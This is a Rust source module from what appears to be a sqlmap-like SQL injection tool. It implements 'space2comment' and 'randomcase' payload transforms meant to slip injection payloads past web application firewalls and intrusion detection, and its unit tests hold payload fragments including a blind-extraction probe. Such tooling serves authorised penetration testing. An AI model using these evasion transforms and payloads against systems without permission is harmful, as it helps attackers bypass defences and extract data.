//! Payload transformations ("tamper scripts") for WAF/IDS evasion, mirroring
//! sqlmap's tamper library.
//!
//! Every transform here must be **semantics-preserving** so it is safe to apply
//! to any payload, detection and extraction alike (the engine applies the chain
//! in a single chokepoint, [`crate`]-agnostic — see `DetectCtx::inject`). That
//! rules out scripts that rewrite comparison operators (e.g. `equaltolike`),
//! which would corrupt the binary-search payloads (`>`/`<`) used for blind
//! extraction. Transforms touch only the SQL body, never the injection
//! boundary's prefix/suffix.

/// A single payload transformation.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Tamper {
    /// Replace every space with an inline `/**/` comment (sqlmap
    /// `space2comment`). Injected string literals are hex-encoded (`0x...`),
    /// so no space ever sits inside a literal to be corrupted.
    Space2Comment,
    /// Alternate the case of letters outside single-quoted literals (sqlmap
    /// `randomcase`). Deterministic (toggling, not random) so it is testable;
    /// SQL keywords are case-insensitive, so this changes nothing but the
    /// bytes a naive case-sensitive filter matches on.
    RandomCase,
}

impl Tamper {
    /// Parse one tamper name (case-insensitive). `None` if unknown.
    pub fn parse(name: &str) -> Option<Tamper> {
        Some(match name.trim().to_ascii_lowercase().as_str() {
            "space2comment" => Tamper::Space2Comment,
            "randomcase" => Tamper::RandomCase,
            _ => return None,
        })
    }

    /// Every supported tamper name, for `--help`/error messages.
    pub fn names() -> &'static [&'static str] {
        &["space2comment", "randomcase"]
    }

    fn apply_one(self, s: &str) -> String {
        match self {
            Tamper::Space2Comment => s.replace(' ', "/**/"),
            Tamper::RandomCase => {
                let mut out = String::with_capacity(s.len());
                let mut in_quote = false;
                let mut upper = true;
                for c in s.chars() {
                    if c == '\'' {
                        in_quote = !in_quote;
                        out.push(c);
                    } else if !in_quote && c.is_ascii_alphabetic() {
                        out.push(if upper {
                            c.to_ascii_uppercase()
                        } else {
                            c.to_ascii_lowercase()
                        });
                        upper = !upper;
                    } else {
                        out.push(c);
                    }
                }
                out
            }
        }
    }
}

/// Apply a tamper chain left-to-right to a payload.
pub fn apply(chain: &[Tamper], payload: &str) -> String {
    chain
        .iter()
        .fold(payload.to_string(), |acc, t| t.apply_one(&acc))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn empty_chain_is_identity() {
        assert_eq!(apply(&[], " AND 1=1"), " AND 1=1");
    }

    #[test]
    fn space2comment_replaces_spaces() {
        assert_eq!(
            apply(&[Tamper::Space2Comment], " AND 1=1"),
            "/**/AND/**/1=1"
        );
    }

    #[test]
    fn randomcase_toggles_outside_quotes_only() {
        // Letters outside quotes alternate case; the comparison operator and
        // digits are untouched, and the quoted literal is left verbatim so a
        // case-sensitive collation can't flip the boolean result.
        assert_eq!(apply(&[Tamper::RandomCase], " AND 'a'='b'"), " AnD 'a'='b'");
    }

    #[test]
    fn randomcase_preserves_blind_search_operators() {
        // The `>` binary-search payloads must survive untouched.
        let out = apply(&[Tamper::RandomCase], "ASCII(SUBSTRING(x,1,1))>64");
        assert!(out.contains(">64"), "operator and bound intact: {out}");
    }

    #[test]
    fn chain_applies_in_order() {
        // space2comment first, then randomcase over the result.
        let out = apply(&[Tamper::Space2Comment, Tamper::RandomCase], " AND 1=1");
        assert_eq!(out, "/**/AnD/**/1=1");
    }

    #[test]
    fn parse_is_case_insensitive_and_rejects_unknown() {
        assert_eq!(Tamper::parse("Space2Comment"), Some(Tamper::Space2Comment));
        assert_eq!(Tamper::parse("randomcase"), Some(Tamper::RandomCase));
        assert_eq!(Tamper::parse("equaltolike"), None);
    }
}
